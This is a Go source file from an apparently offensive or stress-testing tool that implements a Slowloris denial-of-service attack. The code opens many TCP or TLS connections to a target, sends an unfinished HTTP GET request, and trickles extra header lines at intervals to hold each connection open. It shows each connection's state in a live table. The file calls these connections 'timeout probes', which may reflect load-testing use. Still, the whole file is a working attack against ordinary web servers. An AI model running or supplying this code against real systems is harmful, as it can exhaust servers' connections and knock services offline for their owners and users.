package slowloris

import (
	"bufio"
	"context"
	"crypto/tls"
	"fmt"
	"net"
	"sync"
	"sync/atomic"
	"time"

	"github.com/qxbao/orcat/utils"
	"github.com/qxbao/orcat/utils/models"
	"go.uber.org/zap"
)

type SlowlorisAttack struct {
	models.Attack
	logger *zap.Logger
}

func New(config *utils.Config) *SlowlorisAttack {
	logger, _ := zap.NewDevelopment()

	return &SlowlorisAttack{
		Attack: models.Attack{
			Name:    "Slowloris",
			Version: "1.0",
			Config:  *config,
		},
		logger: logger,
	}
}

var _ models.AttackInterface = (*SlowlorisAttack)(nil)

type probeState string

const (
	statePending probeState = "PENDING"
	stateActive  probeState = "ACTIVE"
	stateClosed  probeState = "CLOSED"
	stateTimeout probeState = "TIMEOUT"
	stateError   probeState = "ERROR"
)

type probeResult struct {
	id        int
	state     probeState
	duration  time.Duration
	chunks    int
	err       string
	startTime time.Time
}

func (s *SlowlorisAttack) Start() error {
	addr := s.Config.GetAddr()
	nThread := *s.Config.Nthread

	s.logger.Info("Starting Slowloris timeout probes",
		zap.String("addr", addr),
		zap.Int("threads", nThread),
		zap.Duration("interval", *s.Config.Interval),
		zap.Duration("max_duration", *s.Config.MaxDuration),
		zap.Bool("tls", *s.Config.UseTLS),
		zap.Bool("skip_tls_verify", *s.Config.SkipTLS),
		zap.String("sni", *s.Config.SNI),
	)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	results := make([]probeResult, nThread)
	var mu sync.Mutex
	var wg sync.WaitGroup

	go func() {
		tick := time.NewTicker(1 * time.Second)
		defer tick.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-tick.C:
				mu.Lock()
				for i := range results {
					if results[i].state == stateActive && !results[i].startTime.IsZero() {
						results[i].duration = time.Since(results[i].startTime)
					}
				}
				mu.Unlock()
			}
		}
	}()

	for i := 0; i < nThread; i++ {
		results[i] = probeResult{
			id:    i + 1,
			state: statePending,
		}
	}

	for i := 0; i < nThread; i++ {
		id := i + 1
		wg.Add(1)
		go func(id int, res *probeResult) {
			defer wg.Done()
			s.runProbe(ctx, id, res, &mu)
		}(id, &results[i])
		time.Sleep(100 * time.Millisecond)
	}

	ticker := time.NewTicker(300 * time.Millisecond)
	defer ticker.Stop()

	go func() {
		wg.Wait()
		cancel()
	}()

	for {
		select {
		case <-ctx.Done():
			mu.Lock()
			printTable(results)
			mu.Unlock()
			fmt.Println()
			s.logger.Info("All probes completed")
			return nil
		case <-ticker.C:
			mu.Lock()
			printTable(results)
			mu.Unlock()
		}
	}
}

func (s *SlowlorisAttack) runProbe(ctx context.Context, id int, res *probeResult, mu *sync.Mutex) {
	start := time.Now()
	mu.Lock()
	res.id = id
	res.state = statePending
	res.chunks = 0
	res.duration = 0
	res.err = ""
	mu.Unlock()

	dialer := &net.Dialer{
		Timeout: *s.Config.DialTimeout,
	}
	var conn net.Conn
	var err error

	if *s.Config.UseTLS {
		tlsConf := &tls.Config{
			ServerName:         *s.Config.SNI,
			InsecureSkipVerify: *s.Config.SkipTLS,
		}
		d := &tls.Dialer{NetDialer: dialer, Config: tlsConf}
		conn, err = d.DialContext(ctx, "tcp", s.Config.GetAddr())
	} else {
		conn, err = dialer.DialContext(ctx, "tcp", s.Config.GetAddr())
	}

	if err != nil {
		mu.Lock()
		res.state = stateError
		res.err = fmt.Sprintf("dial: %v", err)
		res.duration = time.Since(start)
		mu.Unlock()
		return
	}
	defer conn.Close()

	mu.Lock()
	res.state = stateActive
	res.startTime = start
	mu.Unlock()
	header := fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: probe\r\n", *s.Config.OriginHost)
	if _, err := conn.Write([]byte(header)); err != nil {
		mu.Lock()
		res.state = stateError
		res.err = fmt.Sprintf("write: %v", err)
		res.duration = time.Since(start)
		mu.Unlock()
		return
	}

	reader := bufio.NewReader(conn)
	var closed int32
	go func() {
		for {
			_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
			_, err := reader.Peek(1)
			if err != nil {
				if ne, ok := err.(net.Error); ok && ne.Timeout() {
					select {
					case <-ctx.Done():
						return
					default:
						continue
					}
				}
				atomic.StoreInt32(&closed, 1)
				return
			}
			atomic.StoreInt32(&closed, 1)
			return
		}
	}()

	tick := time.NewTicker(*s.Config.Interval)
	defer tick.Stop()

	for {
		select {
		case <-ctx.Done():
			mu.Lock()
			res.state = stateTimeout
			res.duration = time.Since(start)
			mu.Unlock()
			return
		case <-tick.C:
			if atomic.LoadInt32(&closed) == 1 {
				mu.Lock()
				res.state = stateClosed
				res.duration = time.Since(start)
				mu.Unlock()
				return
			}
			line := fmt.Sprintf("X-Probe-%d: %d\r\n", id, res.chunks)
			if _, err := conn.Write([]byte(line)); err != nil {
				mu.Lock()
				res.state = stateError
				res.err = err.Error()
				res.duration = time.Since(start)
				mu.Unlock()
				return
			}
			mu.Lock()
			res.chunks++
			mu.Unlock()
			if time.Since(start) > *s.Config.MaxDuration {
				mu.Lock()
				res.state = stateTimeout
				res.duration = time.Since(start)
				mu.Unlock()
				return
			}
		}
	}
}

func printTable(results []probeResult) {
	fmt.Print("\033[H\033[2J")
	fmt.Printf("%-5s %-10s %-10s %-8s %s\n", "ID", "STATE", "DURATION", "CHUNKS", "ERR")
	for _, r := range results {
		fmt.Printf("%-5d %-10s %-10v %-8d %s\n",
			r.id, r.state, r.duration.Truncate(100*time.Millisecond), r.chunks, r.err)
	}
}
